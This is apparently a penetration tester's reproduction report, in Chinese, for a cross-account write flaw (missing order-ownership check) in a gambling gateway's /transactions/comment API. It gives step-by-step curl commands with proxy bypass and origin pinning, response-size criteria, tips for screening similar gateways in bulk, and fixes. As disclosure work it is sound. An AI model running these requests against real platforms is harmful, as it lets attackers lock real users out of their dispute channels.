# PHP module 路由博彩网关：/transactions/comment 跨账号写报告（订单归属校验缺失）

## 0. 一句话结论

`POST /api/v1/index.php` + `module=/transactions/comment` **只按请求体里的 `txId` 定位订单，不校验该订单是否属于当前 `accessId`**。任意普通会员用他人订单号即可写入一条报告（200 `SUCCESS`，真实落库），并使订单归属人之后对同一订单提交被拒「`Report already submitted.`」。report 记录按 `txId` 全局共享 ⇒ 跨账号可写、可锁死他人报告位。

**定级 low（不要越报）**：无金额、无订单状态机影响（余额逐字段不变），comment 正文不能从客户端接口回读；实际危害是「占用并锁死真实用户的争议反馈入口」。

## 1. 前置条件

- **两个自建会员账号** A（订单归属人）与 B（越权写入者），各自独立 `login` 取 `accessId` + `accessToken`。
  - token 是纯 form body 参数，无 Cookie、无 Authorization 头。
  - **不可共用同一个 token**：同账号重新 login 会踢掉旧 token，两个"身份"必须是两条独立会话。
- `merchantId`（本实例 10967）。
- 请求必须发到**该租户装载 module 路由的 API Host**（从 `GET /?merchantId=<MID>` 内联 `var CONFIG` 取，通常 ≠ 站点主域）。打主站域会得到 SPA 404 / 108B 权限档 = 典型假阴性。
- 一条属于 A、当前可被评论的订单（`DEPOSIT` 建单即可，无需真实付款；实测对 `CANCELLED` 状态的充值单同样可评论）。
- 平台代理对该目标的 TLS 中断会造成假阴性：必须 `curl --noproxy '*'` 直连源站，串行 ≥2.2s。

## 2. 协议指纹与三态基线

响应统一包裹 `{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}` ⇒ 即 module 参数路由型网关。

| 响应 | 含义 |
|---|---|
| `200 / 86B` `{"status":"SUCCESS","data":null,...}` | 写入成功（或对不存在 txId 的静默丢弃） |
| `200 / 118B` `{"status":"ERROR","data":{"message":"Report already submitted."}}` | 该 txId 的报告位已被占用（**本漏洞的核心判据**） |
| `200 / 108B` `Invalid Action!` | module 未注册 / Host 不对（该租户 module 路由未加载） |
| `200 / 108B` 一类 `Invalid Access!` | token 失效或 accessId 与 token 不配对 |

## 3. 复现步骤

### 3.1 基线（必做）

```bash
BASE=https://<API_HOST>; R="--resolve <API_HOST>:443:<ORIGIN_IP>"
MID=<merchantId>; AID=<A_accessId>; TOK_A=<A_accessToken>; BID=<B_accessId>; TOK_B=<B_accessToken>

curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/syncData&merchantId=$MID&accessId=$AID&accessToken=$TOK_A&callback=1" \
  -o A_sync0.json -w '%{http_code} %{size_download}B\n'
```

记录 `cash` / `lifetimeDeposit` / `wallet`，用于批尾零资金复核。

### 3.2 A 建一条自己名下、可被评论的订单

```bash
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -F 'module=/transactions/insert' -F "merchantId=$MID" -F type=DEPOSIT -F bankId=<bankId> -F bank=<bankCode> \
  -F bankAccountNumber=<自造卡号> -F 'bankAccountName=QA TESTER' -F method=Online -F amount=10 -F pin= \
  -F trxID=QA<自造流水号> -F 'datetime=2026-01-01 00:00:00' -F callback=1 -F walletIsAdmin= \
  -F "accessId=$AID" -F "accessToken=$TOK_A" -F 'slip=@probe.png;type=image/png'
# 期望 200/86B {"status":"SUCCESS","data":null}
```

随后 `module=/transactions/getAllTransactions` 里出现该单，记下其 `txId`（本实例为 11 位数字，如 17398700380）。

### 3.3 B 用**自己的** token 对 A 的 txId 写报告

```bash
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/transactions/comment&txId=<A的txId>&comment=XRQZ-crossaccount-probe&merchantId=$MID&accessId=$BID&accessToken=$TOK_B&callback=1"
# 期望 200/86B {"status":"SUCCESS","data":null,...}  ← 攻击成立（跨账号写）
```

### 3.4 决定性反证（缺这一步不算闭环）

```bash
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/transactions/comment&txId=<同一txId>&comment=XRQZ-owncontrol&merchantId=$MID&accessId=$AID&accessToken=$TOK_A&callback=1"
# 期望 200/118B {"status":"ERROR","data":{"message":"Report already submitted."}}
```

归属人自己被拒 ⇒ ① B 的写入真实落库（不是无副作用回显）；② report 记录按 txId 全局共享，B 的写入占掉了 A 自己的报告位。

### 3.5 反向对称 + 阳性对照 + 边界

| 动作 | 期望 | 作用 |
|---|---|---|
| A 先对第二条自有订单 `txId2` 提交 | `85B SUCCESS` | 建立干净基线 |
| B 随后对 `txId2` 提交 | `118B Report already submitted.` | **反向对称**，排除单条偶发 |
| B 对自己订单提交 | `85B SUCCESS` | 阳性对照：B 链路本身正常 |
| B 对不存在 `txId=99999999999` 提交 | `86B SUCCESS` | 不校验订单存在性；不存在性 oracle **不成立** |

### 3.6 危害边界（必测，避免误报）

```bash
# comment 不可回读
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/transactions/getAllTransactions&merchantId=$MID&accessId=$AID&accessToken=$TOK_A&callback=1" \
  -o A_tx.json -w '%{http_code} %{size_download}B\n'
grep -c 'XRQZ' A_tx.json   # 期望 0 ⇒ comment 正文不在客户端可读投影里
# 余额逐字段复核（A/B 双侧 syncData 与批首一致）
```

## 4. 前端契约（零请求即可预判）

`views/history/report` 里是：

```js
$.post('/transactions/comment', { txId: <id>, comment: <text> }, ...)
```

只送 `txId` + `comment`，**没有任何用户维度参数**——服务端若不做「txId + 当前 accessId」双条件查询，必然退化为按主键直写。打同类 gateway 时，先在 bundle 里 grep 所有只带业务主键的 `$.post` 字面量，按此模式批量筛。

## 5. 判据速查

| 观察 | 判定 |
|---|---|
| B token + A 的 txId → `86B SUCCESS` | 跨账号写成立（前提：B 链路阳性对照通过） |
| A token + 同一 txId → `118B Report already submitted.` | 写入真实落库且占位（核心判据） |
| 反向在第二条订单上复现 | 排除偶发 |
| 不存在 txId 也回 `SUCCESS` | 不做存在性校验；不得据此构造存在性 oracle |
| 批前后余额逐字段不变 | 无资金影响，定级不越界 |
| B 写入后 A 仍能成功提交 | **结论不成立**（服务端有别处归属过滤或按用户分表） |

## 6. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 回 108B `Invalid Action!` | `module=/transactions/comment` 未在该 Host 的 module 白名单注册；确认 Host 取的是该租户 API 域 |
| 回 108B `Invalid Access!` | `accessId`/`accessToken` 失配对，或该 token 已被同账号重新 login 踢掉 |
| 回 SPA HTML / 404 | 打到了主站前端域名，不是 module 路由 API Host |
| B 的提交就回 `Report already submitted.` | 该 txId 之前已被任何人提交过（含你自己早前的测试）；换一条新订单重做 3.3 |
| A 提交仍成功（没出现 already submitted） | 服务端确实做了归属隔离 ⇒ 本漏洞不成立，别硬报 |
| 请求 000 / TLS EOF | 走了平台 mitm 代理；加 `--noproxy '*'` + `--resolve` |
| 余额字段读不到 | `module=/users/syncData` 需有效会话；换 A 的 token 复核 |

## 7. 边界与未测（不要当结论）

1. **comment 正文不可回读**：`getAllTransactions` 的 `details` 内无 `comment` 键，本租户 bundle 内也无订单详情接口字面量 ⇒ 不能声称「可注入客服可见内容」以外的效果。
2. **无存在性 oracle**：不存在的 txId 同样 `SUCCESS`（静默丢弃），所以 `SUCCESS` 不等于「该单存在」。
3. **txId 可枚举性未实测**：观察到的是 11 位递增型数字，理论上有批量枚举风险，但本次未做批量验证，勿写入结论。
4. 报告位被占用后能否由运营侧清除 / 是否可按订单类型（DEPOSIT/WITHDRAW）分表，未测。
5. 是否存在服务端对 comment 长度/内容的额外校验，未测（只用 24–26 字符探针）。

## 8. 修复建议

1. `UPDATE ... WHERE tx_id = ? AND member_id = ?`（归属条件进 SQL），或先查订单再比对 `order.memberId === session.accessId`，不匹配返回统一错误。
2. `/transactions/comment` 同时校验订单存在性与可评论状态（如 pending/cancelled 才可提交），拒绝不存在 txId。
3. 报告唯一键改为 `(tx_id, member_id)`，而不是全局 `tx_id`；这样他人写入不会锁死归属人。
4. 该类「只带业务主键」的会员写接口应做一轮全量审计：`grep` 前端 `$.post('/xxx',{id:...})` 契约，逐个补归属校验。